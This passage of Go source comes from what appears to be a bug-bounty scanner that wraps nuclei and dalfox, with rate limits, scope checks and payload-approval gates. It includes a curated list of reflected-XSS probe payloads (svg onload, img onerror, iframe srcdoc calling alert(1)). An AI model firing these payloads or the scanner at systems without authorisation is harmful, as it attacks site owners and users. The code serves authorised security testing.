		strat  *strategy.Strategy
		sigAdd string
		note   string
	}
	variants := []planVariant{{filter: baseFilter, strat: strat}}
	if baseFilter.Tag != "" {
		f := baseFilter
		f.Tag = ""
		variants = append(variants, planVariant{filter: f, strat: stratWithoutPicks(strat, "tags"),
			sigAdd: " relaxed=notag", note: "preflight relaxed: dropped -tags " + baseFilter.Tag})
	}
	// laneB severity shard: before dropping severity entirely
	// (0.149 sev-low relaxed straight to all severities, 10414
	// runnable incl. info - denominator blow-up, shard spent
	// on whatever sorted first), widen to critical,high. The
	// shard universe stays the high-value pool (~4158 of the
	// dist bundle) and severity priority packs critical first.
	if baseFilter.Severity != "" && baseFilter.Severity != "critical,high" {
		f := baseFilter
		f.Tag = ""
		f.Severity = "critical,high"
		variants = append(variants, planVariant{filter: f, strat: stratWithSeverityPick(strat, "sev-critical-high"),
			sigAdd: " relaxed=crit-high", note: "preflight relaxed: severity widened to critical,high (strategy severity " + baseFilter.Severity + " left nominal runnable or excluded the critical pool)"})
	}
	if baseFilter.Severity != "" {
		f := baseFilter
		f.Tag = ""
		f.Severity = ""
		variants = append(variants, planVariant{filter: f, strat: stratWithoutPicks(strat, "tags", "severity"),
			sigAdd: " relaxed=notag-nosev", note: "preflight relaxed: dropped -tags/-severity"})
	}
	planned := false
	for vi, v := range variants {
		// Tools-run lane D: price the shard by the targets nuclei
		// will actually receive. Input-source S77 sends ONE root
		// (-u roots[0]) but the ledger priced len(roots)=200
		// endpoints, shrinking the shard to 5 of 50 runnable
		// templates (5.4s run, ~10 runs/cycle).
		pricingRoots := roots
		if strat != nil && strat.Picks["input-source"] == "S77" && len(roots) > 0 {
			pricingRoots = roots[:1]
		}
		led, lerr := planNucleiShard(selectedDir, pricingRoots, nucleiFilterSig(strat, opts, blindServer)+v.sigAdd, lease.Rate, budget, v.filter)
		if lerr != nil {
			if errors.Is(lerr, errNucleiNoRunnable) {
				continue // expand the filter and replan
			}
			ledgerNote = "ledger off (" + lerr.Error() + ") whole-dir run"
			break
		}
		listFile, werr := led.writeShardList(tmp)
		if werr != nil {
			ledgerNote = "ledger off (" + werr.Error() + ") whole-dir run"
			break
		}
		// next20261222: relax not only on 0 runnable. The
		// 0.147 strategy (sev=low + tag=exposure) left 4 of
		// 967 runnable and coverage was nominal.
		// laneB: nucleiNeedsRelax also fires when the severity
		// pick excludes a critical pool >= half the runnable
		// pool (0.148 sev-high), widening via the ladder
		// (drop tag -> critical,high -> all) while a variant
		// remains.
		if vi < len(variants)-1 && nucleiNeedsRelax(led, v.filter) {
			ledgerNote = fmt.Sprintf("preflight relaxed: only %d of %d templates runnable under %s - expanding filter; ", led.Total, led.RawTotal, v.filter.describe())
			continue
		}
		ledger = led
		params.TemplateList = listFile
		argvStrat = v.strat
		if v.note != "" {
			ledgerNote += v.note + "; "
		}
		planned = true
		break
	}
	if !planned && ledgerNote == "" {
		// Every variant preflighted empty: honest skip, no FTL.
		raw := countNucleiTemplates([]string{selectedDir})
		return nil, journalSkipNote("nuclei", fmt.Sprintf(
			"nuclei skipped: 0 runnable templates in selected dir %s (%d template file(s) raw) under %s even after dropping -tags/-severity - not handing nuclei an empty set",
			selectedDir, raw, baseFilter.describe())), nil, 0, 0, nucleiShardInfo{}
	}
	argv := nucleiArgvEx(path, tdirs, targets, outFile, header, opts, argvStrat, roots, params)
	var combined []byte
	var runErr error
	var exit int
	var ms int64
	var lastArgv []string
	lastTimedOut := false
	outFileUsed := outFile
	attempts := 0
	shardDropped := false
	var lastStdout, lastStderr []byte
	lastVerdict := toolwatch.Verdict{}
	attemptArgvs := nucleiAttemptArgvs(argv, params.TemplateList, nucleiShardDropDir(selectedDir))
	for attempt, attemptArgv := range attemptArgvs {
		if params.TemplateList != "" && !containsArgvToken(attemptArgv, params.TemplateList) {
			shardDropped = true
		}
		if attempt > 0 {
			outFileUsed = filepath.Join(tmp, fmt.Sprintf("nuclei-%d.jsonl", attempt+1))
			attemptArgv = setNucleiOutFile(attemptArgv, outFileUsed)
		}
		lastArgv = attemptArgv
		attempts++
		events.Emit(events.ToolStart(attemptArgv))
		start := time.Now()
		// Integration (laneB x laneC): toolwatch soft AND
		// hard cap are this shard's REMAINING lane budget
		// (laneB), never the full NucleiTimeout - a 1.5x
		// extension past budget would eat the next shards
		// and break the multi-shard loop's total. -o file
		// growth + output + CPU are progress; a hung shard
		// stall-kills by name inside the budget, freeing
		// the remainder for the next shard.
		ctx, cancel := context.WithCancel(core.HuntContext())
		cmd := boundToolCmd(exec.CommandContext(ctx, attemptArgv[0], attemptArgv[1:]...))
		// Batch 9 (PDCP, one identity four consumers): a stored
		// PDCP key reaches nuclei as PDCP_API_KEY on the child
		// env (the shared ProjectDiscovery auth code reads it).
		// -auth is NEVER passed: the bare flag starts an
		// interactive prompt that would hang a non-interactive
		// run, and -auth=<key> would put the key on argv.
		// Without a stored key the env is empty and nuclei runs
		// exactly as before (cloud features stay off - the
		// runner passes no -cloud-upload/-dashboard flags).
		if env := nucleiPDCPEnv(); len(env) > 0 {
			cmd.Env = append(os.Environ(), env...)
		}
		stdoutBuf := &toolwatch.CountingWriter{}
		stderrBuf := &toolwatch.CountingWriter{}
		cmd.Stdout = stdoutBuf
		cmd.Stderr = stderrBuf
		watched := runWatchedCmd(ctx, cancel, cmd, "nuclei", attemptArgv,
			budget, budget, []string{outFileUsed})
		runErr = watched.Err
		lastVerdict = watched.Verdict
		combined = append(stdoutBuf.Bytes(), stderrBuf.Bytes()...)
		ms = time.Since(start).Milliseconds()
		timedOut := watched.TimedOut() || ctx.Err() != nil
		lastTimedOut = timedOut
		cancel()
		exit = -1
		if cmd.ProcessState != nil {
			exit = cmd.ProcessState.ExitCode()
		}
		lastStdout = append([]byte{}, stdoutBuf.Bytes()...)
		lastStderr = append([]byte{}, stderrBuf.Bytes()...)
		// Journal a superseded attempt now; the FINAL attempt is
		// journalled after the ledger commit + output-file parse
		// below, so a proven-clean run (exit 0, -o file parsed,
		// ledger shard committed) records done instead of
		// degraded-empty for its by-design empty -silent stdout.
		// An unproven final attempt keeps degraded/failed/timeout.
		if !timedOut && runErr != nil && isNoTemplatesFTL(string(combined)) && attempt+1 < len(attemptArgvs) {
			recordExternalToolRun("nuclei", attemptArgv, exit, ms, lastStdout, lastStderr, runErr.Error())
		}
		if timedOut {
			// phase374: parse partial -o file; hits + timeout note,
			// never 0-by-error.
			events.Emit(events.ToolDone(attemptArgv, -1, ms, watchNote("nuclei", budget, lastVerdict)+" - parsing partial -o output"))
			runErr = nil
			break
		}
		if runErr == nil {
			break
		}
		if !isNoTemplatesFTL(string(combined)) {
			break
		}
		events.Emit(events.ToolDone(attemptArgv, exit, ms, fmt.Sprintf("nuclei attempt %d/%d: no templates for this filter set - retrying with relaxed filters", attempt+1, len(attemptArgvs))))
	}
	if strat != nil && lastArgv != nil {
		strat.ExecutedArgv = append([]string{}, lastArgv...)
	}
	// Lane B: feed a subprocess 429 into the global gate, count
	// tool traffic as a labelled estimate, and commit the ledger
	// shard (clean exit only marks coverage done).
	core.ReportSubprocessOutcome(hosts, string(combined))
	core.AddToolRequestsEstimate(int64(lease.Rate) * ms / 1000)
	if ledger != nil {
		outcome := "failed"
		if shardDropped {
			// The shard itself was dropped for the whole-dir
			// fallback: its templates were not dispatched as a
			// shard, so mark nothing done and do not halve for a
			// whole-dir timeout either. The next run replans the
			// same shard under the prefilter.
			outcome = "shard-drop"
			if lastTimedOut {
				outcome = "shard-drop-timeout"
			} else if runErr == nil {
				outcome = "shard-drop-clean"
			}
		} else if lastTimedOut && lastVerdict.Reason == "stalled" {
			outcome = "stalled"
		} else if lastTimedOut {
			outcome = "timeout"
		} else if runErr == nil {
			outcome = "clean"
		}
		if cerr := ledger.commit(outcome); cerr != nil {
			ledgerNote += "ledger commit failed: " + cerr.Error()
		} else {
			ledgerNote += ledger.summary()
		}
	}
	if runErr != nil {
		note := fmt.Sprintf("nuclei failed (exit %d) after %d attempt(s), selected dir %s | %s | %s: %s",
			exit, attempts, selectedDir, ledgerNote, blindNote, tailString(string(combined), 300))
		recordNucleiFinalRun(lastArgv, exit, ms, lastStdout, lastStderr, runErr.Error(), -1, ledgerNote)
		events.Emit(events.ToolDone(lastArgv, exit, ms, note))
		return nil, "", fmt.Errorf("%s", note), 0, 0, nucleiShardInfo{}
	}
	data, err := os.ReadFile(outFileUsed)
	if err != nil {
		// Exit 0 but the findings file is unreadable: unproven,
		// so degraded-empty, never a claimed clean scan.
		recordNucleiFinalRun(lastArgv, exit, ms, lastStdout, lastStderr, "degraded-empty: exit 0 but nuclei output file unreadable: "+err.Error(), -1, ledgerNote)
		events.Emit(events.ToolDone(lastArgv, exit, ms, "nuclei done, output unreadable: "+err.Error()))
		return nil, "", fmt.Errorf("nuclei: cannot read output: %w", err), 0, 0, nucleiShardInfo{}
	}
	tmplCount := countNucleiTemplates([]string{selectedDir}) // lane B: selected -t dir only, never the candidate sum
	if ledger != nil && ledger.RawTotal > 0 {
		tmplCount = ledger.RawTotal
	}
	var cands []core.Candidate
	seenHit := map[string]bool{}
	n := 0
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		var hit nucleiHit
		if err := json.Unmarshal([]byte(line), &hit); err != nil || hit.TemplateID == "" || hit.MatchedAt == "" {
			continue
		}
		if s != nil {
			if pu, perr := url.Parse(hit.MatchedAt); perr == nil && pu.Host != "" && !s.HostAllowed(pu.Hostname()) {
				continue // batch10: OOS matched-at never a candidate
			}
		}
		if seenHit[hit.TemplateID+"|"+hit.MatchedAt] {
			continue
		}
		seenHit[hit.TemplateID+"|"+hit.MatchedAt] = true
		root := ""
		for _, r := range roots {
			if strings.HasPrefix(hit.MatchedAt, r) {
				root = r
				break
			}
		}
		sum := sha256.Sum256([]byte(hit.TemplateID + "\n" + hit.MatchedAt))
		matcherCount, matcherCond := nucleiTemplateMatchers(hit.TemplatePath, selectedDir, hit.TemplateID)
		// Nuclei emits the CWE lowercase ("cwe-200"); normalize
		// to "CWE-200" (bare "200" and "CWE-200" also map here).
		cwe := ""
		if len(hit.Info.Classification.CWEID) > 0 {
			cwe = "CWE-" + strings.ToUpper(strings.TrimPrefix(strings.ToLower(hit.Info.Classification.CWEID[0]), "cwe-"))
		}
		n++
		cands = append(cands, core.Candidate{
			ID:         fmt.Sprintf("EV-NUCLEI-%03d", n),
			Module:     "tools_nuclei",
			Title:      "Nuclei: " + hit.Info.Name + " on " + hit.MatchedAt,
			URL:        hit.MatchedAt,
			Severity:   mapNucleiSeverity(hit.Info.Severity),
			Confidence: "Medium",
			OWASP:      owaspForCWE(cwe),
			CWE:        cwe,
			Proof: fmt.Sprintf("nuclei:%s sha256:%s matched %s | template: %s | root: %s | severity: %s | matchers=%d matchers-condition=%s matcher-name=%s | templates_in_selected_dir=%d tdir=%s | %s | %s | rate=%d/s",
				hit.TemplateID, hex.EncodeToString(sum[:]), hit.MatchedAt, hit.TemplateID, root, hit.Info.Severity, matcherCount, matcherCond, hit.MatcherName, tmplCount, selectedDir, ledgerNote, blindNote, lease.Rate),
		})
	}
	note := fmt.Sprintf("nuclei: %d finding(s), %d template(s) in selected dir %s | %s | %s | rate=%d/s aggregate-lease", len(cands), tmplCount, selectedDir, ledgerNote, blindNote, lease.Rate)
	// Lane D coverage truth: the warning is runnable-ratio based
	// (995 raw / ~1 runnable live produced NO warning before,
	// because it only fired for a <=1-template dir), and the
	// coverage line + cap record make selected/filtered(reason
	// breakdown)/runnable/shard/findings journal-reconstructable.
	coverageWarning := ""
	if ledger != nil {
		note += " | " + nucleiCoverageLine(ledger.RawTotal, ledger.FilteredOut, ledger.Total, len(ledger.shard), len(cands), ledger.FilterReasons)
		coverageWarning = nucleiCoverageWarning(ledger.RawTotal, ledger.Total)
	} else {
		coverageWarning = nucleiCoverageWarning(tmplCount, tmplCount)
	}
	if tmplCount <= 1 {
		note += " - WARNING bundled 1-template set only, coverage is minimal"
		// P2 honesty: name a larger candidate that lost the
		// selection, so a tiny selected set is never silent.
		for _, cand := range tdirs {
			if cand == selectedDir {
				continue
			}
			if n := countNucleiTemplates([]string{cand}); n > tmplCount {
				note += fmt.Sprintf(" - larger templates candidate exists: %s (%d template(s))", cand, n)
				break
			}
		}
	}
	// Proven outcome: output file read and parsed above and the
	// ledger shard committed (evidence in note). parsedRecords=0
	// with a clean exit is a proven-clean scan (done); a timeout
	// keeps its timeout classification with the partial count.
	parsedRecords := 0
	for _, line := range strings.Split(string(data), "\n") {
		if strings.TrimSpace(line) != "" {
			parsedRecords++
		}
	}
	finalErr := ""
	if lastTimedOut {
		// Integration: name the toolwatch verdict (stalled
		// is not a timeout); budget is laneB's remaining
		// shard budget, not the full NucleiTimeout.
		if lastVerdict.Reason != "" {
			finalErr = watchNote("nuclei", budget, lastVerdict)
		} else {
			finalErr = "timeout after " + budget.String()
		}
		// Lane D: partial harvest first-class in the journal.
		events.Emit(events.ToolPartial("nuclei", reasonOr(lastVerdict), len(data), parsedRecords))
	}
	// Capture tee: findings file ka asal content journal
	// stdout excerpt banta hai (-silent process stdout khali
	// hota hai; pehle excerpt hamesha blank tha). File khali
	// ho to note summary excerpt hai, named as summary.
	journalOut := data
	if len(journalOut) == 0 {
		journalOut = []byte("[nuclei output file empty: 0 finding record(s)] " + note)
	}
	recordNucleiFinalRun(lastArgv, exit, ms, journalOut, lastStderr, finalErr, parsedRecords, note)
	events.Emit(events.ToolDone(lastArgv, exit, ms, note))
	done, total := 0, 0
	info := nucleiShardInfo{}
	if ledger != nil {
		done, total = len(ledger.Done), ledger.Total
		if ledger.LastOutcome == "cycle-complete" {
			done = total
		}
		info = nucleiShardInfo{dispatched: len(ledger.shard), raw: ledger.RawTotal,
			runnable: ledger.Total, reasons: ledger.FilterReasons}
	}
	if tmplCount <= 1 || coverageWarning != "" {
		return cands, note, nil, done, total, info
	}
	return cands, "", nil, done, total, info
}

// dropNucleiFlag removes one flag and its value from an argv:
// "-tags cve" (both tokens) or "-tags=cve" (one token). Any other
// token is kept in order. Used by the no-templates retry: the
// strategy's filters are relaxed one at a time. The input argv is
// never mutated.
func dropNucleiFlag(argv []string, flag string) []string {
	out := make([]string, 0, len(argv))
	for i := 0; i < len(argv); i++ {
		tok := argv[i]
		if tok == flag {
			if i+1 < len(argv) && !strings.HasPrefix(argv[i+1], "-") {
				i++
			}
			continue
		}
		if strings.HasPrefix(tok, flag+"=") {
			continue
		}
		out = append(out, tok)
	}
	return out
}

// setNucleiOutFile rewrites the -o value in an argv (a retry writes
// its own output file, so a failed attempt's output can never be
// mistaken for the successful attempt's). Returns a copy; the input
// argv is untouched. When no -o flag is present the argv is
// returned unchanged.
func setNucleiOutFile(argv []string, path string) []string {
	out := append([]string{}, argv...)
	for i := 0; i+1 < len(out); i++ {
		if out[i] == "-o" {
			out[i+1] = path
			return out
		}
	}
	return out
}

// stratWithoutPicks returns a copy of strat with the named
// picks cleared (preflight relaxation); the original strategy
// is never mutated. nil strat stays nil.
func stratWithoutPicks(strat *strategy.Strategy, picks ...string) *strategy.Strategy {
	if strat == nil {
		return nil
	}
	cp := *strat
	cp.Picks = map[string]string{}
	for k, v := range strat.Picks {
		cp.Picks[k] = v
	}
	for _, p := range picks {
		cp.Picks[p] = ""
	}
	return &cp
}

// stratWithSeverityPick returns a copy of strat with the
// severity pick replaced and tags cleared (relax ladder
// critical,high widening); the original is never mutated.
func stratWithSeverityPick(strat *strategy.Strategy, sevPick string) *strategy.Strategy {
	cp := stratWithoutPicks(strat, "tags")
	if cp == nil {
		return nil
	}
	cp.Picks["severity"] = sevPick
	return cp
}

// nucleiShardDropDir is the whole-dir fallback for the final
// retry: the selected dir's http/ subdir when it holds templates
// (skips loading the excluded cloud/code/file/headless sets),
// else the selected dir itself.
func nucleiShardDropDir(selectedDir string) string {
	if httpDir := filepath.Join(selectedDir, "http"); dirHasTemplateFiles(httpDir) {
		return httpDir
	}
	return selectedDir
}

// setNucleiTemplateArg rewrites the -t value in an argv copy.
func setNucleiTemplateArg(argv []string, path string) []string {
	out := append([]string{}, argv...)
	for i := 0; i+1 < len(out); i++ {
		if out[i] == "-t" {
			out[i+1] = path
			return out
		}
	}
	return out
}

func containsArgvToken(argv []string, tok string) bool {
	for _, a := range argv {
		if a == tok {
			return true
		}
	}
	return false
}

// nucleiAttemptArgvs builds the FTL retry ladder, deduped:
// 1) as planned, 2) drop -tags, 3) drop -tags+-severity,
// 4) shard-drop: -t whole selected dir (http/ subdir preferred)
// with both filters gone. The shard-drop step only exists when
// a ledger shard list is in play; a baseline whole-dir run has
// nothing to drop. -etags/-ept safety pins survive every step.
func nucleiAttemptArgvs(argv []string, shardList, dropDir string) [][]string {
	noTags := dropNucleiFlag(argv, "-tags")
	noTagsSev := dropNucleiFlag(noTags, "-severity")
	variants := [][]string{argv, noTags, noTagsSev}
	if shardList != "" && dropDir != "" {
		variants = append(variants, setNucleiTemplateArg(noTagsSev, dropDir))
	}
	var out [][]string
	for _, v := range variants {
		dup := false
		for _, e := range out {
			if sameArgv(v, e) {
				dup = true
				break
			}
		}
		if !dup {
			out = append(out, v)
		}
	}
	return out
}

// sameArgv reports whether two argvs hold the same tokens in order.
func sameArgv(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

// isNoTemplatesFTL reports whether nuclei's output is the
// "no templates provided for scan" failure: the template set
// resolved, but the -severity/-tags filters matched zero
// templates. Only this failure is retried with relaxed filters.
func isNoTemplatesFTL(output string) bool {
	return strings.Contains(output, "no templates provided")
}

// dalfoxHit is one entry of dalfox v2's --format json output: a
// JSON array, one object per finding. "type" is "R" (reflected) or
// "V" (verified by the headless browser — absent when
// --skip-headless is set); "data" is the full PoC URL. There is no
// "verified" boolean and no "results" wrapper in v2.13.1.
type dalfoxHit struct {
	Type     string `json:"type"`
	Data     string `json:"data"`
	Param    string `json:"param"`
	Payload  string `json:"payload"`
	CWE      string `json:"cwe"`
	Severity string `json:"severity"`
}

// parseDalfox parses dalfox's JSON output (a bare array) and keeps
// only reflected/verified hits with a payload. "R" is reflection
// only — the candidate it becomes is never confirmed without a
// live DOM trace (the validate branch rejects it with that reason).
func parseDalfox(out []byte) []dalfoxHit {
	var arr []dalfoxHit
	if err := json.Unmarshal(out, &arr); err != nil {
		// phase374: JSONL shape (v3-style / --format jsonl) -
		// one object per line; decorated lines skipped.
		for _, line := range strings.Split(string(out), "\n") {
			line = strings.TrimSpace(line)
			if !strings.HasPrefix(line, "{") {
				continue
			}
			var h dalfoxHit
			if json.Unmarshal([]byte(line), &h) == nil {
				arr = append(arr, h)
			}
		}
	}
	var hits []dalfoxHit
	for _, h := range arr {
		// A = AST-detected (stronger than R); I = info, dropped.
		if (h.Type == "R" || h.Type == "V" || h.Type == "A") && h.Payload != "" && h.Data != "" {
			hits = append(hits, h)
		}
	}
	return hits
}

// dalfoxMajor fingerprints the installed dalfox from --help:
// v2 (Go) has url/file subcommands; v3 (Rust) has scan. Unknown
// shape must BLOCK, never silent-clean with wrong argv.
func dalfoxMajor(help string) int {
	if strings.Contains(help, "Use single target mode") {
		return 2
	}
	if strings.Contains(help, "scan") && strings.Contains(help, "--workers") {
		return 3
	}
	return 0
}

// dalfoxMajorFromVersion parses a dalfox version banner
// ("v2.13.0" from the v2 `version` subcommand, "dalfox 3.x"
// style from v3 --version) into its major, or 0 when no
// v<major>. token is present. ANSI colour codes are ignored
// by scanning for the digit run after a v/V boundary.
func dalfoxMajorFromVersion(out string) int {
	for i := 0; i+2 < len(out); i++ {
		if (out[i] == 'v' || out[i] == 'V') && out[i+1] >= '0' && out[i+1] <= '9' {
			j := i + 1
			n := 0
			for j < len(out) && out[j] >= '0' && out[j] <= '9' {
				n = n*10 + int(out[j]-'0')
				j++
			}
			if j < len(out) && out[j] == '.' && n > 0 {
				return n
			}
		}
	}
	return 0
}

// probeDalfoxMajor asks the installed binary who it is before
// any argv is guessed: `version` subcommand first (v2 shape),
// then --help fingerprint. 0 = unknown; caller must BLOCK
// (fail-closed), never fall through to v2 argv on probe error.
func probeDalfoxMajor(path string) int {
	if out, _, _, _ := runRecon("", 15*time.Second, -1, path, "version"); len(out) > 0 {
		if m := dalfoxMajorFromVersion(string(out)); m != 0 {
			return m
		}
	}
	if out, _, _, _ := runRecon("", 15*time.Second, -1, path, "--help"); len(out) > 0 {
		return dalfoxMajor(string(out))
	}
	return 0
}

// firstQueryParam returns the first query param name of raw, or "".
func firstQueryParam(raw string) string {
	u, err := url.Parse(raw)
	if err != nil || u.RawQuery == "" {
		return ""
	}
	first := strings.Split(u.RawQuery, "&")[0]
	if i := strings.Index(first, "="); i >= 0 {
		return first[:i]
	}
	return first
}

// RunDalfox runs dalfox against up to 5 param URLs from the
// inventory and returns its verified reflected-XSS hits as
// candidates. payloads must be true (dalfox sends XSS probes, so
// it shares the payload gate); skip is non-empty when the run did
// not happen; err is non-nil only when every URL failed.
// dalfoxReachable probes the URL with one plain GET (no payloads).
// Any HTTP response counts as reachable; only a transport error
// (refused, DNS, timeout, unsupported scheme) counts as
// unreachable. No redirects are followed (dalfox itself runs with
// FollowRedirect false). The plain GET carries no header:
// reachability does not depend on the X-Bug-Bounty identifier.
// pacePlainProbe waits on the global per-host gate before a
// plain-client probe to the target (deepwave: dalfox
// preflight + dirsearch calibration used a bare http.Client
// -- no scope client, no rate gate -- so up to 8 marker GETs
// fired back-to-back beside the hunt's paced traffic,
// aggregate past the scope cap and invisible to the 429
// breaker). Host is parsed from the probe URL; an
// unparseable/hostless URL paces nothing (the send itself
// will fail). Rate is the hard scope cap 5/sec; the gate's
// strictest-scope-wins rule keeps a lower scope rate.
func pacePlainProbe(ctx context.Context, rawURL string) {
	u, err := url.Parse(rawURL)
	if err != nil || u.Hostname() == "" {
		return
	}
	_ = core.GlobalHostLimiter{}.WaitCtx(ctx, u.Hostname(), 5)
}

func dalfoxReachable(u string) bool {
	ctx, cancel := context.WithTimeout(core.HuntContext(), 10*time.Second)
	defer cancel()
	pacePlainProbe(ctx, u)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		return false
	}
	client := &http.Client{
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	_ = resp.Body.Close()
	return true
}

// dalfoxArgv builds the dalfox argv. Wave2-R politeness:
// dalfox defaults to 100 concurrent workers; 1 worker with a
// 200ms delay caps it at the scope 5 req/sec. At that rate the
// full payload set exceeds any sane per-URL timeout (measured:
// twin reflection URL >240s, findings lost), so stop at the
// first finding per URL - one candidate per URL is what
// validate needs, and dedup collapses repeats anyway.
func dalfoxArgv(path, u, header string) []string {
	return dalfoxArgvRate(path, u, header, 5)
}

// dalfoxArgvRate is dalfoxArgv at a granted aggregate-budget rate:
// 1 worker with delay 1000/rate ms caps it at that req/sec.
func dalfoxArgvRate(path, u, header string, rate int) []string {
	return dalfoxArgvMajor(path, u, header, rate, 2)
}

// dalfoxArgvMajor builds the argv for the PROBED major version.
// v2 (Go, installed 2.13.0): url subcommand, --worker,
// --skip-mining-all/--skip-bav/--skip-headless, --limit-result.
// v3 (Rust rewrite): scan subcommand, --workers, --skip-mining,
// --limit, -f jsonl, --rate-limit; BAV/headless flags retired
// upstream (migration doc), -H unchanged. v3 argv is
// fixture-tested only until a v3 binary is installed - the
// probe, not a guess, selects it. Unknown major returns nil;
// the caller blocks before reaching here.
func dalfoxArgvMajor(path, u, header string, rate, major int) []string {
	return dalfoxArgvMajorParams(path, u, header, rate, major, nil, "")
}

// dalfoxCuratedPayloads is the bounded corroboration set (lane
// E, 19 Dec 2026). Dalfox's full payload set at the 5 req/s
// budget never finishes on a clean/encoded URL (lab-measured:
// >110s reflecting, >90s encoded, 42-61 requests in -- the
// discovery phase alone burns the budget), so every hunt row
// was timeout-empty. SHIKARI's own h16 hunter already carries
// the deep per-context payload work; dalfox's job here is
// independent corroboration, so it runs a curated set that
// finishes in seconds. No bare javascript: payload -- reflected
// as page text it mints a false R hit (lab-proven).
var dalfoxCuratedPayloads = []string{
	`"><svg onload=alert(1)>`,
	`<svg onload=alert(1)>`,
	`"><img src=x onerror=alert(1)>`,
	`<img src=x onerror=alert(1)>`,
	`"><details open ontoggle=alert(1)>`,
	`<details open ontoggle=alert(1)>`,
	`"><body onload=alert(1)>`,
	`"><math><mtext><script>alert(1)</script>`,
	`"><svg><animate onbegin=alert(1) attributeName=x dur=1s>`,
	`<svg><animate onbegin=alert(1) attributeName=x dur=1s>`,
	`'"><svg onload=alert(1)>`,
	`"><iframe srcdoc="<svg onload=alert(1)>">`,
}

// dalfoxReflectingParams is the pre-flight that makes dalfox
// actually finish (lane E): one benign marker GET per query
// param (cap 8); a param qualifies only when the marker's
// metacharacters come back RAW (unencoded). Encoded reflection
// is not dalfox-exploitable and h16's context logic already
// grades it -- running dalfox there only burns the timeout.
// Returns (qualifying params, reachable). No payloads are sent.
func dalfoxReflectingParams(rawURL, header string) ([]string, bool) {
	u, err := url.Parse(rawURL)
	if err != nil {
		return nil, false
	}
	q := u.Query()
	var names []string
	for k := range q {
		names = append(names, k)
	}
	sort.Strings(names)
	if len(names) > 8 {
		names = names[:8]
	}
	const marker = "shikari7x9<>\""
	reachable := false
	var out []string
	for _, name := range names {
		probe := *u
		pq := u.Query()
		pq.Set(name, marker)
		probe.RawQuery = pq.Encode()
		ctx, cancel := context.WithTimeout(core.HuntContext(), 10*time.Second)
		pacePlainProbe(ctx, probe.String())
		req, rerr := http.NewRequestWithContext(ctx, http.MethodGet, probe.String(), nil)
		if rerr != nil {
			cancel()
			continue
		}
		if i := strings.Index(header, ":"); i > 0 {
			req.Header.Set(strings.TrimSpace(header[:i]), strings.TrimSpace(header[i+1:]))
		}
		client := &http.Client{CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		}}
		resp, derr := client.Do(req)
		if derr != nil {
			cancel()
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		_ = resp.Body.Close()
		cancel()
		reachable = true
		if strings.Contains(string(body), marker) {
			out = append(out, name)
		}
	}
	if len(names) == 0 {
		return nil, dalfoxReachable(rawURL)
	}
	return out, reachable
}

func dalfoxArgvMajorParams(path, u, header string, rate, major int, params []string, payloadFile string) []string {
	if rate < 1 {
		rate = 1
	}
	if rate > 5 {
		rate = 5
	}
	var argv []string
	switch major {
	case 2:
		argv = []string{path, "url", u, "--format", "json", "--no-color", "--timeout", dalfoxPerReq, "--skip-headless", "--skip-mining-all", "--skip-bav", "--skip-grepping", "--context-aware", "--worker", "1", "--delay", fmt.Sprint(1000 / rate), "--limit-result", "1"}
		if len(params) > 0 {
			argv = append(argv, "--skip-discovery")
			for _, prm := range params {
				argv = append(argv, "-p", prm)
			}
		}
		if payloadFile != "" {
			argv = append(argv, "--only-custom-payload", "--custom-payload", payloadFile)
		}
	case 3:
		argv = []string{path, "scan", u, "-f", "jsonl", "--no-color", "--silence", "--timeout", dalfoxPerReq, "--skip-mining", "--workers", "1", "--delay", fmt.Sprint(1000 / rate), "--rate-limit", fmt.Sprint(rate), "--limit", "1"}
	default:
		return nil
	}
	if strings.TrimSpace(header) != "" {
		argv = append(argv, "-H", header)
	}
	return argv
}

func RunDalfox(inv discovery.Inventory, payloads bool, header string, strat *strategy.Strategy) ([]core.Candidate, string, error) {
	if !payloads {
		return nil, journalSkipNote("dalfox", "dalfox needs --payloads --approve payloads (it sends XSS probes)"), nil
	}
	path, _, ok := tools.Resolve("dalfox")
	if !ok {
		return nil, journalSkipNote("dalfox", "dalfox not installed - run `shikari tools install dalfox`"), nil
	}
	// P0 lane C version probe: argv is chosen by the probed
	// major (v2 url / v3 scan), never guessed. Probe failure or
	// an unknown major BLOCKS - the old code fell through to
	// v2 argv when the help probe itself failed.
	major := probeDalfoxMajor(path)
	if major != 2 && major != 3 {
		return nil, fmt.Sprintf("BLOCKED:dalfox-version could not probe installed dalfox major (major=%d); argv not guessed", major), nil
	}
	// Lane J2: shape-diverse pre-flight pool (25 shapes); the
	// scan cap below stays maxDalfoxURLs qualifying URLs.
	urls := laneJ2DalfoxPool(inv, maxDalfoxPreflightURLs)
	if len(urls) == 0 {
		return nil, "no param URLs in inventory for dalfox", nil
	}
	// Flow execution routing: every dalfox flow is
	// approve:payloads, so without that grant the plan denies
	// the launch here even if a caller forgot its own payload
	// gate. No plan (flag off) allows, exactly as before.
	if gateErr := core.FlowExecutionGate("dalfox"); gateErr != nil {
		return nil, journalSkipNote("dalfox", "dalfox skipped: "+gateErr.Error()), nil
	}
	payloadFile := ""
	if major == 2 {
		if f, ferr := os.CreateTemp("", "shikari-dalfox-payloads-*.txt"); ferr == nil {
			_, _ = f.WriteString(strings.Join(dalfoxCuratedPayloads, "\n") + "\n")
			_ = f.Close()
			payloadFile = f.Name()
			defer os.Remove(payloadFile)
		}
	}
	var cands []core.Candidate
	var failures []string
	var skippedURLs []string
	n := 0
	// Tools-run lane D: total dalfox budget + timeout fail-fast.
	// 5 URLs x 240s sequential timeouts could burn 20m; after
	// the first timeout the per-URL cap halves, after the
	// second the remaining URLs are named skipped, and the
	// whole lane is bounded by dalfoxTotalBudget.
	dalfoxStart := time.Now()
	timeouts := 0
	scanned := 0 // Lane J2: qualifying URLs actually scanned (cap maxDalfoxURLs)
	for idx, u := range urls {
		if timeouts >= 2 {
			failures = append(failures, u+": skipped (dalfox timeout fail-fast after 2 timeouts)")
			continue
		}
		if time.Since(dalfoxStart) > dalfoxTotalBudget {
			failures = append(failures, u+": skipped (dalfox total budget "+dalfoxTotalBudget.String()+" exhausted)")
			continue
		}
		_ = idx
